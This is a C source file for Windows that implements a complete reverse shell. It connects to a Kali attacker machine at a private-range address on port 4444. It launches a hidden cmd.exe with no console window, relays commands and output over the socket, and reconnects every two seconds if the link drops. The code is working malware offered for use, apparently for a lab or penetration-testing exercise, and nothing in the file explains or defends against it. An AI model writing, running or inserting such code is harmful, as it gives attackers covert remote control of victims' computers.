#include <winsock2.h>
#include <windows.h>
#include <stdio.h>
#include <string.h>

#pragma comment(lib, "ws2_32.lib")

SOCKET sock = INVALID_SOCKET;

DWORD WINAPI recv_to_cmd(LPVOID lpParam) {
    HANDLE hStdinWrite = (HANDLE)lpParam;
    char buf[1024];
    while (1) {
        int n = recv(sock, buf, sizeof(buf), 0);
        if (n <= 0) break;

        char out[2048];
        int j = 0;
        for (int i = 0; i < n; i++) {
            if (buf[i] == '\r') {
                out[j++] = '\r';
                if (i + 1 < n && buf[i + 1] == '\n') i++;
                out[j++] = '\n';
            } else if (buf[i] == '\n') {
                out[j++] = '\r';
                out[j++] = '\n';
            } else {
                out[j++] = buf[i];
            }
        }

        DWORD written = 0;
        WriteFile(hStdinWrite, out, (DWORD)j, &written, NULL);
    }
    CloseHandle(hStdinWrite);
    return 0;
}

DWORD WINAPI cmd_to_send(LPVOID lpParam) {
    HANDLE hStdoutRead = (HANDLE)lpParam;
    char buf[1024];
    DWORD n = 0;
    while (ReadFile(hStdoutRead, buf, sizeof(buf), &n, NULL) && n > 0) {
        send(sock, buf, n, 0);
    }
    return 0;
}

int main() {
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);

    while (1) {
        sock = socket(AF_INET, SOCK_STREAM, 0);
        struct sockaddr_in addr;
        addr.sin_family = AF_INET;
        addr.sin_port = htons(4444);
        addr.sin_addr.s_addr = inet_addr("172.16.0.4"); // <-- keep your Kali IP

        if (connect(sock, (struct sockaddr*)&addr, sizeof(addr)) == 0) {
            SECURITY_ATTRIBUTES sa;
            ZeroMemory(&sa, sizeof(sa));
            sa.nLength = sizeof(sa);
            sa.bInheritHandle = TRUE;

            HANDLE hStdinRead = NULL, hStdinWrite = NULL;
            HANDLE hStdoutRead = NULL, hStdoutWrite = NULL;
            CreatePipe(&hStdinRead, &hStdinWrite, &sa, 0);
            CreatePipe(&hStdoutRead, &hStdoutWrite, &sa, 0);
            SetHandleInformation(hStdinWrite, HANDLE_FLAG_INHERIT, 0);
            SetHandleInformation(hStdoutRead, HANDLE_FLAG_INHERIT, 0);

            STARTUPINFOA si;
            PROCESS_INFORMATION pi;
            ZeroMemory(&si, sizeof(si));
            si.cb = sizeof(si);
            si.dwFlags = STARTF_USESTDHANDLES;
            si.hStdInput = hStdinRead;
            si.hStdOutput = hStdoutWrite;
            si.hStdError = hStdoutWrite;

            char cmdline[] = "cmd.exe /Q /K";
            BOOL ok = CreateProcessA(NULL, cmdline, NULL, NULL, TRUE,
                CREATE_NO_WINDOW, NULL, NULL, &si, &pi);

            CloseHandle(hStdinRead);
            CloseHandle(hStdoutWrite);

            if (ok) {
                HANDLE t1 = CreateThread(NULL, 0, recv_to_cmd, (LPVOID)hStdinWrite, 0, NULL);
                HANDLE t2 = CreateThread(NULL, 0, cmd_to_send, (LPVOID)hStdoutRead, 0, NULL);

                WaitForSingleObject(pi.hProcess, INFINITE);

                closesocket(sock);
                WaitForSingleObject(t1, 2000);
                WaitForSingleObject(t2, 2000);
                CloseHandle(hStdoutRead);
                CloseHandle(t1);
                CloseHandle(t2);
                CloseHandle(pi.hThread);
                CloseHandle(pi.hProcess);
            } else {
                CloseHandle(hStdinWrite);
                CloseHandle(hStdoutRead);
                closesocket(sock);
            }
        } else {
            closesocket(sock);
        }
        Sleep(2000);
    }
    return 0;
}
